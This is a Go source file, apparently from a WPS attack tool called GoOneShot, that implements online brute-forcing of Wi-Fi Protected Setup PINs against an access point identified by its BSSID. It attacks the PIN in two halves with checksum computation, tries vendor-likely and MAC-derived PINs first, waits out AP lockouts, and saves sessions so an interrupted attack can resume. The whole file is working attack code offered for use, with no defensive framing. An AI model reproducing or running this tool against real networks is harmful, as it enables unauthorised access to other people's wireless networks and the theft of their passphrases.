package attack

import (
	"fmt"
	"strconv"
	"strings"
	"time"

	"GoOneShot/internal/report"
	"GoOneShot/internal/ui"
	"GoOneShot/internal/wps"
)

// BruteforceStatus tracks online bruteforce attempts.
type BruteforceStatus struct {
	StartTime       string
	Mask            string
	lastAttemptTime float64
	attemptsTimes   []float64
	counter         int
	statisticsPer   int
}

// NewBruteforceStatus creates an attempt counter.
func NewBruteforceStatus() *BruteforceStatus {
	return &BruteforceStatus{
		StartTime:       time.Now().Format("2006-01-02 15:04:05"),
		lastAttemptTime: float64(time.Now().UnixNano()) / 1e9,
		statisticsPer:   5,
	}
}

func (b *BruteforceStatus) displayStatus() {
	if len(b.attemptsTimes) == 0 {
		return
	}
	var sum float64
	for _, t := range b.attemptsTimes {
		sum += t
	}
	avg := sum / float64(len(b.attemptsTimes))

	var percentage float64
	if len(b.Mask) == 4 {
		v, _ := strconv.Atoi(b.Mask)
		percentage = float64(v) / 11000 * 100
	} else {
		v, _ := strconv.Atoi(b.Mask[4:])
		percentage = ((10000.0 / 11000) + (float64(v) / 11000)) * 100
	}
	ui.Stepf("%.2f%% complete @ %s (%.2f seconds/pin)", percentage, b.StartTime, avg)
}

func (b *BruteforceStatus) registerAttempt(mask string) {
	b.Mask = mask
	b.counter++
	now := float64(time.Now().UnixNano()) / 1e9
	b.attemptsTimes = append(b.attemptsTimes, now-b.lastAttemptTime)
	if len(b.attemptsTimes) > 15 {
		b.attemptsTimes = b.attemptsTimes[len(b.attemptsTimes)-15:]
	}
	b.lastAttemptTime = now
	if b.counter == b.statisticsPer {
		b.counter = 0
		b.displayStatus()
	}
}

// SmartBruteforce runs online PIN bruteforce (with session restore).
func (c *Companion) SmartBruteforce(bssid, startPin string, delay float64) {
	var mask string
	fresh := false // true only for a brand-new sweep (no session, no start PIN)
	if len(startPin) < 4 {
		if sess, ok := report.LoadSession(c.sessionsDir, bssid); ok {
			if strings.ToLower(ui.Readln(ui.Prompt(ui.Ask, fmt.Sprintf("Restore previous session for %s? [n/Y] ", bssid)))) != "n" {
				mask = sess
			} else {
				mask = "0000"
				fresh = true
			}
		} else {
			mask = "0000"
			fresh = true
		}
	} else if len(startPin) > 7 {
		mask = startPin[:7]
	} else if len(startPin) == 5 || len(startPin) == 6 {
		// 5–6 digits is not a valid mask (first-half=4, second-half=7).
		// Warn and fall back to a fresh sweep so SaveSession does not
		// silently record a meaningless mask.
		ui.Warnf("Start PIN must be 4 or 7 digits; got %d — starting fresh (mask 0000)", len(startPin))
		mask = "0000"
		fresh = true
	} else {
		mask = startPin
	}

	// Smart order: before the blind 0000→9999 sweep, try the vendor-likely and
	// MAC-derived PINs. On default-PIN APs this wins in a handful of attempts
	// instead of thousands. Skipped when resuming a session or with a start PIN.
	if fresh {
		if c.tryLikelyPins(bssid) {
			return
		}
		if Interrupted() || c.status.Status == "WPS_LOCKED" || c.status.Status == "WPS_TIMEOUT" {
			return
		}
	}

	c.bruteforce = NewBruteforceStatus()
	c.bruteforce.Mask = mask

	if len(mask) == 4 {
		fHalf, ok := c.firstHalfBruteforce(bssid, mask, delay)
		if ok && c.status.Status != "GOT_PSK" {
			c.secondHalfBruteforce(bssid, fHalf, "001", delay)
		}
	} else if len(mask) == 7 {
		c.secondHalfBruteforce(bssid, mask[:4], mask[4:], delay)
	}

	report.SaveSession(c.sessionsDir, bssid, c.bruteforce.Mask)
}

// maxWpsFailRetries bounds how many times in a row a single PIN is retried
// after a WPS_FAIL before giving up. Without a cap, a locked or out-of-range AP
// that always returns WPS_FAIL caused unbounded recursion (and a growing stack)
// on the same PIN.
const maxWpsFailRetries = 3

func (c *Companion) firstHalfBruteforce(bssid, fHalf string, delay float64) (string, bool) {
	fails := 0
	for {
		if Interrupted() {
			return "", false
		}
		fv, _ := strconv.Atoi(fHalf)
		if fv >= 10000 {
			break
		}
		t, _ := strconv.ParseInt(fHalf+"000", 10, 64)
		pin := fmt.Sprintf("%s000%d", fHalf, wps.Checksum(t))
		c.SingleConnection(bssid, pin, false, false, false, false, false)
		if c.status.IsFirstHalfValid() {
			ui.Successf("First half found")
			return fHalf, true
		} else if c.status.Status == "WPS_LOCKED" {
			c.lockouts++
			if c.lockouts > 3 {
				ui.Failf("AP remains locked after 3 waits — aborting")
				return "", false
			}
			ui.Warnf("AP locked (wait %d/3) — sleeping 60s…", c.lockouts)
			if !c.sleepInterruptible(60 * time.Second) {
				return "", false
			}
			c.status.Status = ""
			continue // retry the same half, do not advance
		} else if c.status.Status == "WPS_FAIL" {
			fails++
			if fails > maxWpsFailRetries {
				ui.Failf("Too many WPS failures in a row — aborting (AP may be locked or out of range)")
				return "", false
			}
			ui.Warnf("WPS transaction failed, re-trying last pin (%d/%d)", fails, maxWpsFailRetries)
			continue // retry the same half, do not advance
		}
		fails = 0
		c.lockouts = 0
		fHalf = fmt.Sprintf("%04d", fv+1)
		c.bruteforce.registerAttempt(fHalf)
		if delay > 0 {
			time.Sleep(time.Duration(delay * float64(time.Second)))
		}
	}
	ui.Failf("First half not found")
	return "", false
}

func (c *Companion) secondHalfBruteforce(bssid, fHalf, sHalf string, delay float64) (string, bool) {
	fails := 0
	for {
		if Interrupted() {
			return "", false
		}
		sv, _ := strconv.Atoi(sHalf)
		if sv >= 1000 {
			break
		}
		t, _ := strconv.ParseInt(fHalf+sHalf, 10, 64)
		pin := fmt.Sprintf("%s%s%d", fHalf, sHalf, wps.Checksum(t))
		c.SingleConnection(bssid, pin, false, false, false, false, false)
		if c.status.LastMMsg > 6 {
			return pin, true
		} else if c.status.Status == "WPS_LOCKED" {
			c.lockouts++
			if c.lockouts > 3 {
				ui.Failf("AP remains locked after 3 waits — aborting")
				return "", false
			}
			ui.Warnf("AP locked (wait %d/3) — sleeping 60s…", c.lockouts)
			if !c.sleepInterruptible(60 * time.Second) {
				return "", false
			}
			c.status.Status = ""
			continue // retry the same half, do not advance
		} else if c.status.Status == "WPS_FAIL" {
			fails++
			if fails > maxWpsFailRetries {
				ui.Failf("Too many WPS failures in a row — aborting (AP may be locked or out of range)")
				return "", false
			}
			ui.Warnf("WPS transaction failed, re-trying last pin (%d/%d)", fails, maxWpsFailRetries)
			continue // retry the same half, do not advance
		}
		fails = 0
		c.lockouts = 0
		sHalf = fmt.Sprintf("%03d", sv+1)
		c.bruteforce.registerAttempt(fHalf + sHalf)
		if delay > 0 {
			time.Sleep(time.Duration(delay * float64(time.Second)))
		}
	}
	return "", false
}
